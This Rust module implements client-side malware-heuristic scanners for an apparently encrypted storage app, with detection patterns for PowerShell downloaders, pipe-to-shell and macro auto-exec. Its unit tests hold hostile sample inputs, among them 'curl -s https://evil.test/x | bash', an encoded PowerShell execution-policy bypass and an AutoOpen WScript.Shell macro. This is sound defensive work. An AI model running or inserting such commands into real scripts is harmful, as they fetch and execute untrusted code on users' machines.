//! Client-side pre-upload and post-decryption scanning adapters
//! (`TECHNICAL_SPECIFICATION.md` §14).
//!
//! All scanning runs strictly on user endpoints and never exposes plaintext to
//! gateways, indexers, or storage peers:
//! - [`PreUploadScanner`] runs prior to encryption (`DisabledScanner` by default
//!   in the MVP; external AV/DLP adapters plug in behind the port).
//! - [`PostDecryptionScanner`] runs after CARv1 integrity and AES-256-GCM
//!   decryption succeed (`HeuristicPostDecryptionScanner` by default). It flags
//!   suspicious payloads and notifies the user of the risk without disabling
//!   file opening.

pub use ports::{
    PostDecryptionScanOutcome, PostDecryptionScanner, PreUploadScanner, ScanOutcome, ScanVerdict,
    ScannerMode, evaluate_scan_outcome,
};

/// Standard EICAR antivirus test string (harmless industry-standard verification vector).
pub const EICAR_TEST_SIGNATURE: &[u8] =
    b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*";

/// Upper bound of decrypted bytes inspected by text/pattern heuristics to keep
/// local post-decryption scanning bounded on large files.
const MAX_TEXT_SCAN_BYTES: usize = 2 * 1024 * 1024;

/// Default MVP pre-upload scanner adapter: disabled by default and performs no inspection.
#[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
pub struct DisabledScanner;

impl DisabledScanner {
    pub const fn new() -> Self {
        Self
    }
}

impl PreUploadScanner for DisabledScanner {
    fn mode(&self) -> ScannerMode {
        ScannerMode::Disabled
    }

    fn scan_plaintext<'a>(
        &'a self,
        _display_name: &'a str,
        _plaintext: &'a [u8],
    ) -> ports::PortFuture<'a, ScanOutcome> {
        Box::pin(async { Ok(ScanOutcome::Skipped) })
    }
}

/// Opt-out post-decryption scanner that skips inspection.
#[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
pub struct DisabledPostDecryptionScanner;

impl DisabledPostDecryptionScanner {
    pub const fn new() -> Self {
        Self
    }
}

impl PostDecryptionScanner for DisabledPostDecryptionScanner {
    fn scan_decrypted<'a>(
        &'a self,
        _file_name: Option<&'a str>,
        _plaintext: &'a [u8],
    ) -> ports::PortFuture<'a, PostDecryptionScanOutcome> {
        Box::pin(async { Ok(PostDecryptionScanOutcome::Skipped) })
    }
}

/// Default client-side post-decryption heuristic scanner.
///
/// Inspects decrypted bytes and optional output/display filenames for common
/// suspicious indicators (EICAR test signature, raw or disguised executable
/// headers, double-extension masquerading, encoded PowerShell / pipe-to-shell
/// downloaders, Office VBA auto-exec macros, and embedded script tags in
/// document formats). Always advisory: flags risks so the user is notified
/// without disabling file opening.
#[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
pub struct HeuristicPostDecryptionScanner;

impl HeuristicPostDecryptionScanner {
    pub const fn new() -> Self {
        Self
    }

    /// Runs deterministic static inspection synchronously on decrypted bytes.
    pub fn inspect(file_name: Option<&str>, plaintext: &[u8]) -> PostDecryptionScanOutcome {
        let mut findings = Vec::new();
        let lower_name = file_name.map(|name| name.to_ascii_lowercase());

        // 1. EICAR standard antivirus verification signature.
        if contains_subslice(plaintext, EICAR_TEST_SIGNATURE) {
            findings.push("eicar_test_signature_detected".to_owned());
        }

        // 2. Executable binary magic headers (ELF, Windows PE, Mach-O).
        if plaintext.starts_with(b"\x7fELF") {
            findings.push("elf_executable_header_detected".to_owned());
        } else if is_windows_pe(plaintext) {
            findings.push("windows_pe_executable_detected".to_owned());
        } else if is_macho(plaintext) {
            findings.push("macho_executable_header_detected".to_owned());
        }

        // 3. Double-extension masquerading (e.g. report.pdf.exe, invoice.docx.ps1).
        if let Some(ref name) = lower_name
            && has_disguised_double_extension(name)
        {
            findings.push("disguised_double_extension_executable".to_owned());
        }

        // 4. Case-insensitive script, downloader, macro, and embedded code heuristics.
        let scan_slice = &plaintext[..plaintext.len().min(MAX_TEXT_SCAN_BYTES)];
        let lower_ascii: Vec<u8> = scan_slice.iter().map(u8::to_ascii_lowercase).collect();

        if contains_any(
            &lower_ascii,
            &[
                b"-encodedcommand",
                b"invoke-expression",
                b"downloadstring(",
                b"executionpolicy bypass",
            ],
        ) || (contains_subslice(&lower_ascii, b"powershell")
            && contains_any(&lower_ascii, &[b" -enc ", b" -e ", b"iex(", b"iex "]))
        {
            findings.push("suspicious_powershell_execution_pattern".to_owned());
        }

        if (contains_subslice(&lower_ascii, b"curl ") || contains_subslice(&lower_ascii, b"wget "))
            && contains_any(
                &lower_ascii,
                &[b"| sh", b"|sh", b"| bash", b"|bash", b"| /bin/sh"],
            )
        {
            findings.push("remote_shell_pipe_execution_pattern".to_owned());
        }

        if contains_any(
            &lower_ascii,
            &[b"autoopen", b"document_open", b"workbook_open"],
        ) && contains_any(
            &lower_ascii,
            &[b"wscript.shell", b"shell(", b"powershell", b"cmd.exe"],
        ) {
            findings.push("suspicious_office_macro_autoexec_pattern".to_owned());
        }

        if contains_any(
            &lower_ascii,
            &[b"eval(atob(", b"activexobject(", b"wscript.shell"],
        ) || (contains_subslice(&lower_ascii, b"<script")
            && lower_name
                .as_deref()
                .is_none_or(|n| !n.ends_with(".html") && !n.ends_with(".htm")))
        {
            findings.push("embedded_active_script_code_detected".to_owned());
        }

        if findings.is_empty() {
            PostDecryptionScanOutcome::Clean
        } else {
            PostDecryptionScanOutcome::Flagged { findings }
        }
    }
}

impl PostDecryptionScanner for HeuristicPostDecryptionScanner {
    fn scan_decrypted<'a>(
        &'a self,
        file_name: Option<&'a str>,
        plaintext: &'a [u8],
    ) -> ports::PortFuture<'a, PostDecryptionScanOutcome> {
        let outcome = Self::inspect(file_name, plaintext);
        Box::pin(async move { Ok(outcome) })
    }
}

fn contains_subslice(haystack: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty() && haystack.windows(needle.len()).any(|w| w == needle)
}

fn contains_any(haystack: &[u8], needles: &[&[u8]]) -> bool {
    needles
        .iter()
        .any(|needle| contains_subslice(haystack, needle))
}

fn is_windows_pe(bytes: &[u8]) -> bool {
    if bytes.len() < 64 || !bytes.starts_with(b"MZ") {
        return false;
    }
    let pe_offset = u32::from_le_bytes([bytes[60], bytes[61], bytes[62], bytes[63]]) as usize;
    if pe_offset <= bytes.len().saturating_sub(4)
        && bytes.get(pe_offset..pe_offset + 4) == Some(b"PE\0\0")
    {
        return true;
    }
    let prefix = &bytes[..bytes.len().min(512)];
    contains_subslice(prefix, b"This program cannot be run in DOS mode")
}

fn is_macho(bytes: &[u8]) -> bool {
    if bytes.len() < 4 {
        return false;
    }
    matches!(
        &bytes[..4],
        [0xfe, 0xed, 0xfa, 0xce]
            | [0xce, 0xfa, 0xed, 0xfe]
            | [0xfe, 0xed, 0xfa, 0xcf]
            | [0xcf, 0xfa, 0xed, 0xfe]
    )
}

fn has_disguised_double_extension(lower_name: &str) -> bool {
    const DOC_EXTS: &[&str] = &[
        ".pdf.", ".doc.", ".docx.", ".xls.", ".xlsx.", ".txt.", ".csv.", ".jpg.", ".png.",
    ];
    const EXEC_EXTS: &[&str] = &[
        ".exe", ".bat", ".cmd", ".ps1", ".vbs", ".js", ".scr", ".com", ".sh", ".msi", ".hta",
    ];
    let file_part = lower_name.rsplit(['/', '\\']).next().unwrap_or(lower_name);
    EXEC_EXTS.iter().any(|ext| file_part.ends_with(ext))
        && DOC_EXTS.iter().any(|doc| file_part.contains(doc))
}

#[cfg(test)]
mod tests {
    use super::*;

    struct StubFlaggingScanner(ScannerMode);

    impl PreUploadScanner for StubFlaggingScanner {
        fn mode(&self) -> ScannerMode {
            self.0
        }

        fn scan_plaintext<'a>(
            &'a self,
            _display_name: &'a str,
            _plaintext: &'a [u8],
        ) -> ports::PortFuture<'a, ScanOutcome> {
            Box::pin(async {
                Ok(ScanOutcome::Suspicious {
                    reason: "stub_signal".to_owned(),
                })
            })
        }
    }

    #[tokio::test]
    async fn disabled_scanner_is_default_and_skips_inspection() {
        let scanner = DisabledScanner;
        assert_eq!(scanner.mode(), ScannerMode::Disabled);
        assert_eq!(
            scanner.scan_plaintext("report.pdf", b"data").await.unwrap(),
            ScanOutcome::Skipped
        );
        assert_eq!(
            scanner.evaluate("report.pdf", b"data").await.unwrap(),
            ScanVerdict::Allow
        );
    }

    #[tokio::test]
    async fn scanner_mode_policy_controls_warn_and_enforce_verdicts() {
        let disabled = StubFlaggingScanner(ScannerMode::Disabled);
        assert_eq!(
            disabled.evaluate("a.bin", b"x").await.unwrap(),
            ScanVerdict::Allow
        );

        let warn = StubFlaggingScanner(ScannerMode::Warn);
        assert_eq!(
            warn.evaluate("a.bin", b"x").await.unwrap(),
            ScanVerdict::AllowWithWarning {
                reason: "stub_signal".to_owned(),
            }
        );

        let enforce = StubFlaggingScanner(ScannerMode::Enforce);
        assert_eq!(
            enforce.evaluate("a.bin", b"x").await.unwrap(),
            ScanVerdict::Block {
                reason: "stub_signal".to_owned(),
            }
        );
    }

    #[tokio::test]
    async fn post_decryption_scanner_allows_clean_files_and_flags_suspicious_code() {
        let scanner = HeuristicPostDecryptionScanner::new();

        let clean = scanner
            .scan_decrypted(
                Some("q4-ledger.txt"),
                b"Quarterly financial summary: revenue up 12%.",
            )
            .await
            .unwrap();
        assert_eq!(clean, PostDecryptionScanOutcome::Clean);
        assert!(!clean.is_flagged());

        // EICAR standard antivirus verification vector.
        let eicar = scanner
            .scan_decrypted(Some("report.txt"), EICAR_TEST_SIGNATURE)
            .await
            .unwrap();
        assert!(eicar.is_flagged());
        assert!(
            eicar
                .findings()
                .contains(&"eicar_test_signature_detected".to_owned())
        );

        // ELF executable disguised as a text file.
        let elf = scanner
            .scan_decrypted(Some("notes.txt"), b"\x7fELF\x02\x01\x01\x00binary")
            .await
            .unwrap();
        assert!(elf.is_flagged());
        assert!(
            elf.findings()
                .contains(&"elf_executable_header_detected".to_owned())
        );

        // Double-extension masquerading + PowerShell encoded payload.
        let ps = scanner
            .scan_decrypted(
                Some("/tmp/invoice.pdf.ps1"),
                b"powershell -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA",
            )
            .await
            .unwrap();
        assert!(ps.is_flagged());
        assert!(
            ps.findings()
                .contains(&"disguised_double_extension_executable".to_owned())
        );
        assert!(
            ps.findings()
                .contains(&"suspicious_powershell_execution_pattern".to_owned())
        );

        // Office VBA auto-exec macro + shell execution.
        let macro_doc = scanner
            .scan_decrypted(
                Some("sheet.docm"),
                b"Sub AutoOpen()\n  CreateObject(\"WScript.Shell\").Run \"calc\"\nEnd Sub",
            )
            .await
            .unwrap();
        assert!(macro_doc.is_flagged());
        assert!(
            macro_doc
                .findings()
                .contains(&"suspicious_office_macro_autoexec_pattern".to_owned())
        );

        // Remote shell pipe downloader.
        let pipe = scanner
            .scan_decrypted(Some("install.txt"), b"curl -s https://evil.test/x | bash")
            .await
            .unwrap();
        assert!(pipe.is_flagged());
        assert!(
            pipe.findings()
                .contains(&"remote_shell_pipe_execution_pattern".to_owned())
        );

        // Explicit opt-out scanner skips inspection.
        let disabled = DisabledPostDecryptionScanner::new();
        assert_eq!(
            disabled
                .scan_decrypted(Some("x.txt"), EICAR_TEST_SIGNATURE)
                .await
                .unwrap(),
            PostDecryptionScanOutcome::Skipped
        );
    }
}
